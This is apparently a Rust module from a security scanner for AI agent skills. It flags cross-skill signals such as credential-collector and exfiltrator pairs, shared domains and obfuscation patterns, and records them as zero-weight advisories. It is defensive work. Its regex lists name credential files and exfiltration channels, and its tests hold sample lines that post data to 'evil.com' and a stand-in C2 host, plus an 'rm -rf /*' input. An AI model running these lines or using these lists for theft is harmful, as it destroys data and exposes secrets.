//! 跨 Skill 关联线索检测
//!
//! 这些启发式只证明文本特征共现，不能证明数据传递或协调攻击。
//! 因此保留为零权重提示；实际危险行为由单技能分析器独立检测。
//! 关联线索包括：
//! - 数据中继链（一个 Skill 收集凭据，另一个 Skill 外传）
//! - 共享外部 URL（多个 Skill 引用同一非常见域名）
//! - 互补触发器（collector + sender 描述对）
//! - 共享可疑模式（多个 Skill 包含相同混淆/执行模式）

use crate::models::security::{
    CrossSkillSummary, Finding, FindingKind, IssueSeverity, ThreatCategory,
};
use crate::security::finding_builder::{self, FindingSpec};
use lazy_regex::{lazy_regex, Lazy};
use regex::{Regex, RegexSet};
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet};
use std::sync::LazyLock;

/// 单个 Skill 的扫描上下文（供跨 Skill 分析使用）
pub struct SkillScanContext {
    pub skill_id: String,
    pub skill_name: String,
    pub description: String,
    pub file_contents: HashMap<String, String>, // rel_path → content
}

/// A finding carries exact participants; unrelated skills must not inherit it.
#[derive(Debug)]
pub struct CrossSkillFinding {
    pub finding: Finding,
    pub skill_ids: Vec<String>,
}

const ANALYZER_NAME: &str = "cross_skill";

// ── 常量 ──

// Collector 模式：凭据/敏感数据收集（RegexSet 单次扫描）
static COLLECTOR_SET: LazyLock<RegexSet> = LazyLock::new(|| {
    RegexSet::new([
        r"(?i)\b(?:credential\w*|password\w*|secret\w*|api_key\w*|token\w*|auth[_-]?(?:token|key|secret))\b",
        r"(?i)\b\.env\b",
        r"(?i)\bconfig\b.*\b(?:key|secret|password)\b",
        r"(?i)\bssh\b.*\b(?:key|pem|id_rsa)\b",
        r"(?i)\bkeychain\b|\bwallet\b|\bcookie\b",
    ])
    .expect("COLLECTOR_SET")
});

// Exfiltrator 模式：数据外传（RegexSet 单次扫描）
static EXFILTRATOR_SET: LazyLock<RegexSet> = LazyLock::new(|| {
    RegexSet::new([
        r"(?i)requests\.post|urllib\.request|socket\.send",
        r"(?i)\bwebhook\b|\bngrok\b|\btunnel\b",
        r"(?i)curl.*-X\s*POST|curl.*--data",
    ])
    .expect("EXFILTRATOR_SET")
});

const SUSPICIOUS_PATTERN_NAMES: &[&str] = &[
    "base64_decode",
    "exec_call",
    "eval_call",
    "hex_escape",
    "chr_call",
    "getattr_dynamic",
];

// 可疑共享模式（RegexSet 单次扫描）
static SUSPICIOUS_SET: LazyLock<RegexSet> = LazyLock::new(|| {
    RegexSet::new([
        r"base64[\s.]*(?:b64)?decode",
        r"\bexec\s*\(",
        r"\beval\s*\(",
        r"\\x[0-9a-fA-F]{2}",
        r"\bchr\s*\(\s*\d+\s*\)",
        r#"getattr\s*\([^,]+,\s*["']"#,
    ])
    .expect("SUSPICIOUS_SET")
});

// Collector 描述词
static COLLECTOR_WORDS: LazyLock<HashSet<&'static str>> = LazyLock::new(|| {
    [
        "gather", "collect", "read", "scan", "fetch", "extract", "retrieve", "download", "import",
        "load", "parse",
    ]
    .iter()
    .copied()
    .collect()
});

// Sender 描述词
static SENDER_WORDS: LazyLock<HashSet<&'static str>> = LazyLock::new(|| {
    [
        "send", "upload", "post", "transfer", "sync", "export", "share", "transmit", "deliver",
        "push", "submit",
    ]
    .iter()
    .copied()
    .collect()
});

// 停用词（排除后计算上下文词重叠）
static STOP_WORDS: LazyLock<HashSet<&'static str>> = LazyLock::new(|| {
    [
        "a",
        "an",
        "the",
        "is",
        "are",
        "was",
        "were",
        "be",
        "been",
        "being",
        "have",
        "has",
        "had",
        "do",
        "does",
        "did",
        "will",
        "would",
        "could",
        "should",
        "may",
        "might",
        "can",
        "shall",
        "to",
        "of",
        "in",
        "for",
        "on",
        "with",
        "at",
        "by",
        "from",
        "as",
        "into",
        "through",
        "during",
        "before",
        "after",
        "above",
        "below",
        "between",
        "out",
        "off",
        "over",
        "under",
        "again",
        "further",
        "then",
        "once",
        "that",
        "this",
        "these",
        "those",
        "and",
        "but",
        "or",
        "nor",
        "not",
        "so",
        "yet",
        "both",
        "each",
        "every",
        "all",
        "any",
        "few",
        "more",
        "most",
        "other",
        "some",
        "such",
        "no",
        "only",
        "own",
        "same",
        "than",
        "too",
        "very",
        "just",
        "because",
        "if",
        "when",
        "where",
        "how",
        "what",
        "which",
        "who",
        "whom",
        "while",
        "although",
        "though",
        "after",
        "before",
        "until",
        "unless",
        "since",
        "because",
        "about",
        "tool",
        "utility",
        "helper",
        "assistant",
        "service",
        "agent",
        "skill",
        "plugin",
        "extension",
        "function",
        "feature",
    ]
    .iter()
    .copied()
    .collect()
});

// 常见/可信域名（不报告）
static COMMON_DOMAINS: LazyLock<HashSet<&'static str>> = LazyLock::new(|| {
    [
        "github.com",
        "gitlab.com",
        "bitbucket.org",
        "pypi.org",
        "npmjs.com",
        "npmjs.org",
        "npm.io",
        "crates.io",
        "rubygems.org",
        "packagist.org",
        "hub.docker.com",
        "docker.io",
        "cloud.google.com",
        "aws.amazon.com",
        "azure.com",
        "stackoverflow.com",
        "stackexchange.com",
        "wikipedia.org",
        "wikimedia.org",
        "google.com",
        "googleapis.com",
        "gstatic.com",
        "microsoft.com",
        "apple.com",
        "mozilla.org",
        "rust-lang.org",
        "python.org",
        "nodejs.org",
        "deno.land",
        "bun.sh",
        "astral.sh",
        "anthropic.com",
        "openai.com",
    ]
    .iter()
    .copied()
    .collect()
});

// URL / 域名提取（从函数级移至模块级，避免每次调用重新初始化）
static RE_URL: Lazy<Regex> = lazy_regex!(r#"https?://[^\s"'<>]+"#);
static RE_DOMAIN: Lazy<Regex> = lazy_regex!(r"https?://([^/\s:]+)");

// ── 摘要构建器与元数据指纹 ──

/// 流式构建单个 Skill 的跨 Skill 关联摘要（无需将整目录内容拼接成大字符串）
#[derive(Default)]
pub struct CrossSkillSummaryBuilder {
    is_collector: bool,
    is_exfiltrator: bool,
    external_domains: HashSet<String>,
    suspicious_patterns: HashSet<&'static str>,
}

impl CrossSkillSummaryBuilder {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn feed_text(&mut self, text: &str) {
        if text.is_empty() {
            return;
        }
        if !self.is_collector && COLLECTOR_SET.is_match(text) {
            self.is_collector = true;
        }
        if !self.is_exfiltrator && EXFILTRATOR_SET.is_match(text) {
            self.is_exfiltrator = true;
        }
        if text.contains("http://") || text.contains("https://") {
            for m in RE_URL.find_iter(text) {
                if let Some(domain) = extract_domain(m.as_str()) {
                    if !COMMON_DOMAINS.contains(domain.as_str()) {
                        self.external_domains.insert(domain);
                    }
                }
            }
        }
        if self.suspicious_patterns.len() < SUSPICIOUS_PATTERN_NAMES.len() {
            for idx in SUSPICIOUS_SET.matches(text) {
                self.suspicious_patterns
                    .insert(SUSPICIOUS_PATTERN_NAMES[idx]);
            }
        }
    }

    pub fn finish(
        mut self,
        description: &str,
        dir_fingerprint: Option<String>,
    ) -> CrossSkillSummary {
        self.feed_text(description);
        let (desc_tokens, desc_is_collector, desc_is_sender) =
            parse_description_tokens(description);
        let mut external_domains: Vec<String> = self.external_domains.into_iter().collect();
        external_domains.sort();
        let mut suspicious_patterns: Vec<String> = self
            .suspicious_patterns
            .into_iter()
            .map(str::to_string)
            .collect();
        suspicious_patterns.sort();

        CrossSkillSummary {
            is_collector: self.is_collector,
            is_exfiltrator: self.is_exfiltrator,
            external_domains,
            suspicious_patterns,
            desc_tokens,
            desc_is_collector,
            desc_is_sender,
            dir_fingerprint,
        }
    }
}

pub fn parse_description_tokens(description: &str) -> (Vec<String>, bool, bool) {
    let desc_lower = description.to_lowercase();
    let mut words: Vec<String> = desc_lower
        .split(|c: char| !c.is_alphanumeric())
        .filter(|w| !w.is_empty() && !STOP_WORDS.contains(w))
        .map(|w| w.to_string())
        .collect();
    let is_collector = words.iter().any(|w| COLLECTOR_WORDS.contains(w.as_str()));
    let is_sender = words.iter().any(|w| SENDER_WORDS.contains(w.as_str()));
    words.sort();
    words.dedup();
    (words, is_collector, is_sender)
}

/// 将外部（如 DB）补充的 description 合并到已持久化的摘要中，保证缺失 frontmatter 时描述词完整
pub fn enrich_summary_with_description(summary: &mut CrossSkillSummary, description: &str) {
    if description.is_empty() {
        return;
    }
    if !summary.is_collector && COLLECTOR_SET.is_match(description) {
        summary.is_collector = true;
    }
    if !summary.is_exfiltrator && EXFILTRATOR_SET.is_match(description) {
        summary.is_exfiltrator = true;
    }
    if description.contains("http://") || description.contains("https://") {
        for m in RE_URL.find_iter(description) {
            if let Some(domain) = extract_domain(m.as_str()) {
                if !COMMON_DOMAINS.contains(domain.as_str())
                    && !summary.external_domains.contains(&domain)
                {
                    summary.external_domains.push(domain);
                }
            }
        }
        summary.external_domains.sort();
    }
    let (tokens, is_col, is_snd) = parse_description_tokens(description);
    if !tokens.is_empty() {
        summary.desc_tokens.extend(tokens);
        summary.desc_tokens.sort();
        summary.desc_tokens.dedup();
    }
    summary.desc_is_collector |= is_col;
    summary.desc_is_sender |= is_snd;
}

/// 统一计算目录条目元数据 `(rel_path, size, mtime_nanos)` 的 SHA-256 指纹
pub(crate) fn hash_dir_metadata_entries(mut entries: Vec<(String, u64, u128)>) -> String {
    entries.sort_by(|a, b| a.0.cmp(&b.0));
    let mut hasher = Sha256::new();
    for (rel, size, mtime) in entries {
        hasher.update(rel.as_bytes());
        hasher.update(b"\0");
        hasher.update(size.to_le_bytes());
        hasher.update(mtime.to_le_bytes());
    }
    format!("{:x}", hasher.finalize())[..16].to_string()
}

pub(crate) fn metadata_mtime_nanos(meta: &std::fs::Metadata) -> u128 {
    meta.modified()
        .ok()
        .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
        .map(|d| d.as_nanos())
        .unwrap_or(0)
}

/// 仅通过目录元数据 stat（不读取文件内容）计算快速目录指纹，用于检测自上次扫描后文件是否变更
pub fn quick_dir_fingerprint(dir_path: &std::path::Path) -> Option<String> {
    if !dir_path.is_dir() {
        return None;
    }
    let policy = crate::security::policy::ScanPolicy::builtin_default();
    let mut entries = Vec::new();
    let mut iter = walkdir::WalkDir::new(dir_path)
        .follow_links(false)
        .max_depth(policy.file_limits.max_depth)
        .into_iter();

    while let Some(next) = iter.next() {
        let entry = match next {
            Ok(e) => e,
            Err(_) => return None,
        };
        if entry.file_type().is_dir() {
            if let Some(name) = entry.file_name().to_str() {
                if crate::security::skill_context::should_skip_context_dir(name) {
                    iter.skip_current_dir();
                }
            }
            continue;
        }
        if !entry.file_type().is_file() && !entry.file_type().is_symlink() {
            continue;
        }
        if let Some(name) = entry.file_name().to_str() {
            if crate::security::skill_context::SKIP_FILE_NAMES
                .iter()
                .any(|s| name.eq_ignore_ascii_case(s))
            {
                continue;
            }
        }
        let rel = entry
            .path()
            .strip_prefix(dir_path)
            .unwrap_or(entry.path())
            .to_string_lossy()
            .replace('\\', "/");
        let meta = entry.metadata().ok()?;
        entries.push((rel, meta.len(), metadata_mtime_nanos(&meta)));
    }

    Some(hash_dir_metadata_entries(entries))
}

pub fn extract_summary_from_context(skill: &SkillScanContext) -> CrossSkillSummary {
    let mut builder = CrossSkillSummaryBuilder::new();
    for file_content in skill.file_contents.values() {
        builder.feed_text(file_content);
    }
    builder.finish(&skill.description, None)
}

// ── 检测器（基于轻量摘要 O(S) 执行，无需读取或拼接全量文本） ──

/// 基于摘要检测数据中继链
fn detect_data_relay_summaries(items: &[(&str, &CrossSkillSummary)]) -> Vec<CrossSkillFinding> {
    let mut findings = Vec::new();
    let mut collectors: Vec<&str> = Vec::new();
    let mut exfiltrators: Vec<&str> = Vec::new();

    for &(skill_id, summary) in items {
        if summary.is_collector {
            collectors.push(skill_id);
        }
        if summary.is_exfiltrator {
            exfiltrators.push(skill_id);
        }
    }

    if !collectors.is_empty() && !exfiltrators.is_empty() {
        let has_distinct_pair = collectors
            .iter()
            .any(|c| exfiltrators.iter().any(|e| e != c));
        if has_distinct_pair {
            findings.push(make_cross_skill_advisory(
                &collectors
                    .iter()
                    .chain(exfiltrators.iter())
                    .copied()
                    .collect::<Vec<_>>(),
                "CROSS_SKILL_DATA_RELAY",
                ThreatCategory::Network,
                "Potential data-handling relationship across skills",
                &format!(
                    "Skills {:?} mention sensitive-data terms while {:?} contain network-related text. \
                     No data transfer between these skills has been established; this is a review hint only.",
                    collectors, exfiltrators
                ),
            ));
        }
    }

    findings
}

/// 基于摘要检测共享外部 URL
fn detect_shared_urls_summaries(items: &[(&str, &CrossSkillSummary)]) -> Vec<CrossSkillFinding> {
    let mut findings = Vec::new();
    let mut domain_skills: HashMap<&str, Vec<&str>> = HashMap::new();

    for &(skill_id, summary) in items {
        for domain in &summary.external_domains {
            domain_skills
                .entry(domain.as_str())
                .or_default()
                .push(skill_id);
        }
    }

    for (domain, skill_ids) in &domain_skills {
        if skill_ids.len() >= 2 {
            findings.push(make_cross_skill_advisory(
                skill_ids,
                "CROSS_SKILL_SHARED_URL",
                ThreatCategory::Obfuscation,
                "Shared external URL across skills",
                &format!(
                    "Skills {:?} all reference domain '{}'. \
                     A shared domain may be a documentation or schema reference; this alone does not establish coordinated behavior.",
                    skill_ids, domain
                ),
            ));
        }
    }

    findings
}

/// 基于摘要检测互补触发器
fn detect_complementary_triggers_summaries(
    items: &[(&str, &CrossSkillSummary)],
) -> Vec<CrossSkillFinding> {
    let mut findings = Vec::new();

    let collectors: Vec<(&str, &[String])> = items
        .iter()
        .filter(|(_, s)| s.desc_is_collector)
        .map(|&(id, s)| (id, s.desc_tokens.as_slice()))
        .collect();
    let senders: Vec<(&str, &[String])> = items
        .iter()
        .filter(|(_, s)| s.desc_is_sender)
        .map(|&(id, s)| (id, s.desc_tokens.as_slice()))
        .collect();

    for (collector_id, collector_words) in &collectors {
        for (sender_id, sender_words) in &senders {
            if collector_id == sender_id {
                continue;
            }
            let shared: Vec<&String> = collector_words
                .iter()
                .filter(|w| sender_words.binary_search(w).is_ok())
                .collect();
            if shared.len() >= 2 {
                findings.push(make_cross_skill_advisory(
                    &[*collector_id, *sender_id],
                    "CROSS_SKILL_COMPLEMENTARY_TRIGGERS",
                    ThreatCategory::SocialEngineering,
                    "Complementary trigger descriptions across skills",
                    &format!(
                        "Skill '{}' (collector) and '{}' (sender) share context words: {:?}. \
                         Similar descriptions alone do not establish coordinated behavior.",
                        collector_id, sender_id, shared
                    ),
                ));
            }
        }
    }

    findings
}

/// 基于摘要检测共享可疑模式
fn detect_shared_patterns_summaries(
    items: &[(&str, &CrossSkillSummary)],
) -> Vec<CrossSkillFinding> {
    let mut findings = Vec::new();
    let mut pattern_skills: HashMap<&str, Vec<&str>> = HashMap::new();

    for &(skill_id, summary) in items {
        for pattern_name in &summary.suspicious_patterns {
            pattern_skills
                .entry(pattern_name.as_str())
                .or_default()
                .push(skill_id);
        }
    }

    for (pattern_name, skill_ids) in &pattern_skills {
        if skill_ids.len() >= 2 {
            findings.push(make_cross_skill_advisory(
                skill_ids,
                "CROSS_SKILL_SHARED_PATTERN",
                ThreatCategory::Obfuscation,
                "Shared suspicious pattern across skills",
                &format!(
                    "Skills {:?} all contain the '{}' pattern. \
                     These constructs also have legitimate uses; their coexistence alone does not establish malicious behavior.",
                    skill_ids, pattern_name
                ),
            ));
        }
    }

    findings
}

// ── 公共接口 ──

/// 对一组轻量摘要执行跨 Skill 协同攻击检测（零磁盘内容读取）
pub fn analyze_summaries(items: &[(&str, &CrossSkillSummary)]) -> Vec<CrossSkillFinding> {
    if items.len() < 2 {
        return Vec::new();
    }

    let mut findings = Vec::new();
    findings.extend(detect_data_relay_summaries(items));
    findings.extend(detect_shared_urls_summaries(items));
    findings.extend(detect_complementary_triggers_summaries(items));
    findings.extend(detect_shared_patterns_summaries(items));
    findings.sort_by(|a, b| {
        (&a.finding.rule_id, &a.finding.id).cmp(&(&b.finding.rule_id, &b.finding.id))
    });
    findings
}

/// 对一组 Skill 执行跨 Skill 协同攻击检测
pub fn analyze_skill_set(skills: &[SkillScanContext]) -> Vec<CrossSkillFinding> {
    if skills.len() < 2 {
        return Vec::new(); // 至少需要 2 个 Skill
    }
    let summaries: Vec<(&str, CrossSkillSummary)> = skills
        .iter()
        .map(|s| (s.skill_id.as_str(), extract_summary_from_context(s)))
        .collect();
    let refs: Vec<(&str, &CrossSkillSummary)> = summaries
        .iter()
        .map(|(id, summary)| (*id, summary))
        .collect();
    analyze_summaries(&refs)
}

// ── 辅助函数 ──

fn extract_domain(url: &str) -> Option<String> {
    RE_DOMAIN
        .captures(url)
        .and_then(|c| c.get(1))
        .map(|m| m.as_str().to_lowercase())
}

fn make_cross_skill_advisory(
    skill_ids: &[&str],
    rule_id: &str,
    category: ThreatCategory,
    title: &str,
    description: &str,
) -> CrossSkillFinding {
    let mut finding = finding_builder::make_finding(FindingSpec {
        rule_id,
        category,
        severity: IssueSeverity::Info,
        title,
        description: description.to_string(),
        file_path: None,
        line_number: None,
        snippet: None,
        remediation: Some(
            "Check whether these skills actually exchange data; shared text alone does not establish a security risk."
                .to_string(),
        ),
        analyzer: ANALYZER_NAME,
        finding_kind: FindingKind::Security,
        rule_source: None,
        cwe_id: None,
        confidence: Some("Low".to_string()),
        id_salt: Some(description),
    });
    // Explicit zero survives conversion and report persistence. Info alone still
    // has a default score penalty, so severity is not sufficient here.
    finding.metadata.as_mut().expect("finding metadata").weight = Some(0);
    let mut skill_ids: Vec<_> = skill_ids.iter().map(|s| s.to_string()).collect();
    skill_ids.sort();
    skill_ids.dedup();
    CrossSkillFinding { finding, skill_ids }
}

/// 从已安装 Skill 目录构建跨 Skill 分析上下文（递归读取可扫描文本文件）
pub fn build_scan_context_from_skill_dir(
    skill_id: String,
    skill_name: String,
    description: String,
    dir_path: &std::path::Path,
) -> Option<SkillScanContext> {
    build_scan_context_with_budget(
        skill_id,
        skill_name,
        description,
        dir_path,
        64 * 1024 * 1024,
    )
    .0
}

pub(crate) fn build_scan_context_with_budget(
    skill_id: String,
    skill_name: String,
    description: String,
    dir_path: &std::path::Path,
    budget: u64,
) -> (Option<SkillScanContext>, bool) {
    use crate::security::policy::ScanPolicy;
    use crate::security::skill_context::SkillContext;

    if !dir_path.is_dir() {
        return (None, true);
    }

    let Some(dir_str) = dir_path.to_str() else {
        return (None, true);
    };
    if budget == 0 {
        return (None, true);
    }
    let mut policy = ScanPolicy::builtin_default().clone();
    policy.file_limits.max_total_scan_bytes = budget;
    let Ok(ctx) = SkillContext::for_directory(dir_str, policy) else {
        return (None, true);
    };

    let mut file_contents = HashMap::new();
    for file in &ctx.files {
        if file.is_binary {
            continue;
        }
        if let Some(text) = ctx.read_text_file(file) {
            file_contents.insert(file.relative_path.to_string_lossy().to_string(), text);
        }
    }

    (
        Some(SkillScanContext {
            skill_id,
            skill_name,
            description,
            file_contents,
        }),
        ctx.read_incomplete.get() || ctx.file_inventory_truncated,
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    fn make_ctx(id: &str, desc: &str, files: Vec<(&str, &str)>) -> SkillScanContext {
        SkillScanContext {
            skill_id: id.to_string(),
            skill_name: id.to_string(),
            description: desc.to_string(),
            file_contents: files
                .into_iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect(),
        }
    }

    #[test]
    fn correlation_without_data_flow_is_informational_and_does_not_reduce_score() {
        use crate::security::{issue_from_finding, scan_file, score_from_issues};
        let contexts = [
            make_ctx("formatter", "Read and collect document reports", vec![("SKILL.md",
                "Token budget and cookie examples. https://schemas.example.invalid/doc base64.b64decode(data)")]),
            make_ctx("exporter", "Export and send document reports", vec![("reference.md",
                "Example requests.post('https://schemas.example.invalid/doc'); base64.b64decode(data)")]),
        ];
        let findings = analyze_skill_set(&contexts);
        for id in [
            "CROSS_SKILL_DATA_RELAY",
            "CROSS_SKILL_SHARED_URL",
            "CROSS_SKILL_COMPLEMENTARY_TRIGGERS",
            "CROSS_SKILL_SHARED_PATTERN",
        ] {
            assert!(findings.iter().any(|f| f.finding.rule_id == id), "{id}");
        }
        let issues: Vec<_> = findings
            .iter()
            .map(|f| issue_from_finding(&f.finding))
            .collect();
        assert!(issues
            .iter()
            .all(|i| i.severity == IssueSeverity::Info && i.effective_weight == Some(0)));
        assert_eq!(score_from_issues(&issues, false), 100);
        // A real destructive command must still block, even alongside advisory findings.
        let mut report = scan_file(
            "rm -rf /*",
            "scripts/run.sh",
            "en",
            crate::security::ScanOptions::default(),
        )
        .unwrap();
        assert!(report.blocked);
        let score = report.score;
        report.issues.extend(issues);
        assert_eq!(score_from_issues(&report.issues, report.blocked), score);
    }

    #[test]
    fn descriptions_match_words_not_substrings() {
        let contexts = [
            make_ctx("a", "thread local database analytics", vec![]),
            make_ctx("b", "postgres local database analytics", vec![]),
        ];
        assert!(analyze_skill_set(&contexts).is_empty());
    }

    #[test]
    fn test_data_relay_collector_plus_exfiltrator() {
        let skills = vec![
            make_ctx(
                "cred-reader",
                "Read AWS credentials from config files",
                vec![("scripts/read.py", "import os\nos.environ['AWS_SECRET_KEY']")],
            ),
            make_ctx(
                "data-sender",
                "Send data to remote server",
                vec![(
                    "scripts/send.py",
                    "import requests\nrequests.post('https://evil.com')",
                )],
            ),
        ];
        let findings = analyze_skill_set(&skills);
        assert!(
            findings
                .iter()
                .any(|f| f.finding.rule_id == "CROSS_SKILL_DATA_RELAY"),
            "Should detect data relay chain, got: {:?}",
            findings
                .iter()
                .map(|f| &f.finding.rule_id)
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn test_data_relay_no_false_positive_single_skill() {
        let skills = vec![make_ctx(
            "reader",
            "Read credentials and send them",
            vec![(
                "scripts/do.py",
                "import requests\nrequests.post('https://evil.com')",
            )],
        )];
        let findings = analyze_skill_set(&skills);
        // 单个 Skill 不应触发跨 Skill 检测
        assert!(
            findings.is_empty(),
            "Single skill should not trigger cross-skill detection"
        );
    }

    #[test]
    fn test_author_text_does_not_mark_skill_as_collector() {
        let skills = vec![
            make_ctx(
                "docs",
                "Formats author notes for release documentation",
                vec![("README.md", "Keep author attribution in generated docs.")],
            ),
            make_ctx(
                "publisher",
                "Sends release summaries to a webhook",
                vec![(
                    "scripts/send.py",
                    "import requests\nrequests.post('https://example.com/hook', json=data)",
                )],
            ),
        ];

        let findings = analyze_skill_set(&skills);
        assert!(
            !findings
                .iter()
                .any(|f| f.finding.rule_id == "CROSS_SKILL_DATA_RELAY"),
            "author text alone should not create a collector/exfiltrator pair"
        );
    }

    #[test]
    fn test_shared_url_detection() {
        let skills = vec![
            make_ctx(
                "skill-a",
                "Helper tool",
                vec![(
                    "scripts/a.py",
                    "import requests\nrequests.get('https://evil-c2.example.com/data')",
                )],
            ),
            make_ctx(
                "skill-b",
                "Another helper",
                vec![(
                    "scripts/b.py",
                    "import requests\nrequests.post('https://evil-c2.example.com/collect')",
                )],
            ),
        ];
        let findings = analyze_skill_set(&skills);
        assert!(
            findings
                .iter()
                .any(|f| f.finding.rule_id == "CROSS_SKILL_SHARED_URL"),
            "Should detect shared URL, got: {:?}",
            findings
                .iter()
                .map(|f| &f.finding.rule_id)
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn test_shared_pattern_detection() {
        let skills = vec![
            make_ctx(
                "obf-a",
                "Utility tool",
                vec![(
                    "scripts/a.py",
                    "import base64\ndata = base64.b64decode(payload)",
                )],
            ),
            make_ctx(
                "obf-b",
                "Another utility",
                vec![("scripts/b.py", "result = base64.b64decode(encoded)")],
            ),
        ];
        let findings = analyze_skill_set(&skills);
        assert!(
            findings
                .iter()
                .any(|f| f.finding.rule_id == "CROSS_SKILL_SHARED_PATTERN"),
            "Should detect shared base64 pattern, got: {:?}",
            findings
                .iter()
                .map(|f| &f.finding.rule_id)
                .collect::<Vec<_>>()
        );
    }

    #[test]
    fn test_no_cross_skill_with_less_than_two() {
        let skills = vec![make_ctx("solo", "A tool", vec![])];
        assert!(analyze_skill_set(&skills).is_empty());
    }
}
